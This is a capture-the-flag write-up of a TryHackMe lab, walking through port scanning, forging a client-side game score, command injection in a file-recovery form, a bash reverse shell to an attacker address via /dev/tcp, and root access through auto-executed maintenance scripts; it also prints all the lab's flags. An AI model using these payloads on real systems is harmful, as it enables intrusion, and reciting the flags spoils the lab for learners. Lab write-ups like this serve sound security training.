# The Unwinnable Game

## Information

- Lab: [The Unwinnable Game](https://tryhackme.com/room/sq1-the-unwinnable-game-se4d)
- Category: Web + Boot2Root
- Difficulty: Easy
- Description:
```text
You came up here for a quiet month off. Five of you, from Wareville. The kind of people who get paid to break into things, and who still, somehow, fell for this year's phish. A cabin, some snow, no laptops. That was the plan.

Then you met Sheriff Hashley at the diner, and she poured you the last of the coffee, and she told you about the Creek.

“Five years now. Whole town got locked up one winter (tills, records, the lot) and a note went up on the portal in the square. Said if we ever wanted our files back, all we had to do was beat the game. Just beat the game. Folks have been feeding that thing quarters and nerve ever since. Nobody's ever won. I don't think anybody's meant to.”

She nodded at the window, up toward the peak none of you could quite see through the weather.

“They say it's the Yeti. They always say it's the Yeti. Maybe this year somebody who knows what they're lookin' at could prove it.”

You put your coffee down. Nobody said anything. You all just knew.

The ransom portal is still up in the square, taunting the town. That's where this starts, not by beating the Yeti's game, but by refusing to play it fair.
```

## Kill Chain

1. Scan ports with `rustscan`, find port 22 (ssh) and port 31337 (http, running Werkzeug/Python).
2. Open the web app "Yeti's Ransom Portal", check the `game.js` file, find a hardcoded `SCORE_SECRET` and a `submitScore()` function exposed on the client side.
3. Call `submitScore(1000)` directly in the browser console to fake a winning score and skip the game → get flag 1.
4. Find a Command Injection bug in the "File Recovery" feature (payload: `ahihi;id`).
5. Use the command injection to get a reverse shell as user `relay` → read `user.txt` → flag 2.
6. Check `relay`'s shell history, find that it ran `keygen.py` and then switched to user `operator`.
7. Go to `/opt/cypher-stream`, read `flag_enum.txt` → flag 3, then run `keygen.py` to generate a password for `operator`.
8. `su operator` with the generated password → read `operator.txt` → flag 4.
9. Read the `README` in operator's home folder, find out that `.sh` scripts placed in `maintenance/` get auto-run as root.
10. Drop a `cmd.sh` script into `maintenance/` to list and then read `/root/root.txt` → get the final flag and finish taking over root.

## Solution

First, I check which ports are open on the target IP using `rustscan`

```sh
rustscan -a <IP_MACHINE> -r 1-65535 -- -sC -sV
```

Result:

```sh
...

PORT      STATE SERVICE REASON         VERSION
22/tcp    open  ssh     syn-ack ttl 62 OpenSSH 9.6p1 Ubuntu 3ubuntu13.5 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 18:47:66:a7:64:13:57:62:ef:ea:26:5b:66:5c:6f:cf (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBMnhQIqgnHFZI4zoYLfHNSO0zrJzzJ1uCugtRB7DVyPqqsXEArPjFWyZcD6bJuiLSFwgcwx/zG/X1awtJmlae48=
|   256 df:f0:cf:f0:27:68:8c:32:39:88:52:b0:b2:48:1a:35 (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIE3XyaxBYnv/xcg5aofTdqxm0mkn1wuNTSb0fBybhjaa
31337/tcp open  http    syn-ack ttl 62 Werkzeug httpd 3.1.9 (Python 3.12.3)
|_http-server-header: Werkzeug/3.1.9 Python/3.12.3
| http-methods: 
|_  Supported Methods: OPTIONS HEAD GET
|_http-title: Cypher Creek Ransom Portal
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

...
```

So port `22` is open, and port `31337` is running an http service with a Python backend.

I open `<IP>:31337` in the browser

![alt text](images/image.png)

The "The Yeti's Ransom Portal" page is a small web game (click the Yeti before it vanishes) to try to get the files back from the Bandit Yeti. The current score is 0, and the game is built so that you can't actually win it by playing normally.

Based on the hint in the room's question

```text
Claim the prize the game always promised
```

I guess that the scoring logic lives only on the client side.

I inspect the page, open the Debugger tab, and find a file called `game.js`.

I notice a hardcoded constant `SCORE_SECRET` on the client, and the `submitScore()` function in this code:

```js
const SCORE_SECRET = "yeti-loves-round-numbers";

...

async function submitScore(finalScore) {
  const sig = hmacSha256Hex(SCORE_SECRET, String(finalScore));
  const res = await fetch("/api/score", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ score: finalScore, sig }),
  });
  const data = await res.json();
  const resultEl = document.getElementById("result-message");
  if (data.won) {
    resultEl.textContent = data.message + " Redirecting to the vault...";
    setTimeout(() => {
      window.location.href = "/vault";
    }, 1200);
  } else if (data.ok) {
    resultEl.textContent = "Not this time. Nobody beats the Yeti's game.";
  } else {
    resultEl.textContent = "Error: " + data.error;
  }
}

...
```

In simple terms, this code takes the final score after a game round ends, signs it with HMAC using `SCORE_SECRET`, and sends it to the server with a `POST` request to the `/api/score` endpoint.

So, what happens if I just call this same function myself and send whatever score I want?

Still in Dev Tools, I open the Console tab and type:

```js
submitScore(1000)
```

And it worked!

![alt text](images/image-1.png)

I get the first flag:

```text
THM{never_trust_a_client_side_scoreboard}
```

Next is the `File Recovery` feature. It asks you to type in a name so it can recover a file from the "Cypher Stream".

I try typing a name from the hint, and nothing special happens.

![alt text](images/image-2.png)

But this looks like a perfect setup for a `Command Injection` bug.

My guess is that the input gets passed into a function that runs a system command, so I try this payload:

```sh
ahihi;id
```

![alt text](images/image-3.png)

And it worked — the output of the `id` command shows up right at the end:

```sh
uid=1001(relay) gid=1001(relay) groups=1001(relay)
```

I'll use this bug to get a reverse shell.

On my attacking machine, I open port 4926 to listen:

```sh
nc -lvnp 4926
```

On the target site, I use this payload:

```sh
ahihi;bash -c 'bash -i >& /dev/tcp/192.168.147.45/4926 0>&1'
```

And I get a shell.

![alt text](images/image-4.png)

To answer the second question

```text
Your first foothold on the machine
```

I run these commands:

```sh
relay@tryhackme-2404:~/relay-app$ ls ~
ls ~
relay-app
user.txt
venv
relay@tryhackme-2404:~/relay-app$ cat ~/user.txt
cat ~/user.txt
THM{the_stream_gives_up_its_files}

```

And I get the second flag:

```text
THM{the_stream_gives_up_its_files}
```

Third question:

```text
The relay left notes to itself
```

This question hints that I should check the shell history, so I run:

```sh
relay@tryhackme-2404:~/relay-app$ history
history
    1  whoami
    2  ls -al
    3  cd ..
    4  ls -al
    5  cat user.txt
    6  cd /opt
    7  ls -al
    8  cd cypher-stream
    9  ls -al
   10  python3 keygen.py
   11  cat flag_enum.txt
   12  cat keygen.py
   13  python3 keygen.py
   14  su operator
   15  exit
   16  whoami
   17  ls ~
   18  cat ~/user.txt
   19  history

```

I can see that the `relay` user:

1. Went into the `/opt/cypher-stream` folder
2. Ran the `keygen.py` script and read the `flag_enum.txt` file
3. Switched to user `operator`

I do the same thing and read `flag_enum.txt`

```sh
relay@tryhackme-2404:~/relay-app$ cd /opt/cypher-stream
cd /opt/cypher-stream
relay@tryhackme-2404:/opt/cypher-stream$ cat flag_enum.txt
cat flag_enum.txt
THM{the_key_was_hiding_in_the_comments}
```

And that gives me the third flag.

Next, I run the `keygen.py` script

```sh
relay@tryhackme-2404:/opt/cypher-stream$ python3 keygen.py
python3 keygen.py
88986b5ea2e6d9c5
```

This is most likely the `operator` user's password. I run:

```sh
relay@tryhackme-2404:/opt/cypher-stream$ su operator
su operator
Password: 88986b5ea2e6d9c5

whoami
operator
```

So now I have a shell as `operator`

```sh
cd ~
ls
README
maintenance
operator.txt
```

I read `operator.txt` and find the answer to this question:

```text
The same recipe, every time
```

```sh
cat operator.txt
THM{same_recipe_every_time}
```

Then I read the `README` file:

```sh
cat README
```
```text
Operator,

You don't get sudo. You know why. Whatever needs doing that requires
root, a restart, a cleanup, a config reload, drop it in maintenance/
and it gets picked up and actioned within a few seconds.

Don't make me regret this.

(Y.)
```

This gives us an important clue: `.sh` files placed in the `maintenance` folder can get run as `root`.

So I do this to list the files in `/root`:

```sh
cd maintenance
cat > ~/maintenance/cmd.sh <<'EOF'
ls /root > /tmp/output.txt
chmod 777 /tmp/output.txt
EOF
```

Check it:

```sh
cat /tmp/output.txt
```

```text
callback.conf
root.txt
snap
```

It worked — the flag must be in `root.txt`. I run next:

```sh
cat > ~/maintenance/cmd.sh <<'EOF'
cat /root/root.txt > /tmp/output.txt
EOF
```

Get the flag:

```sh
cat /tmp/output.txt
```

```text
THM{the_yeti_trusted_too_soon}
```

The lab is solved!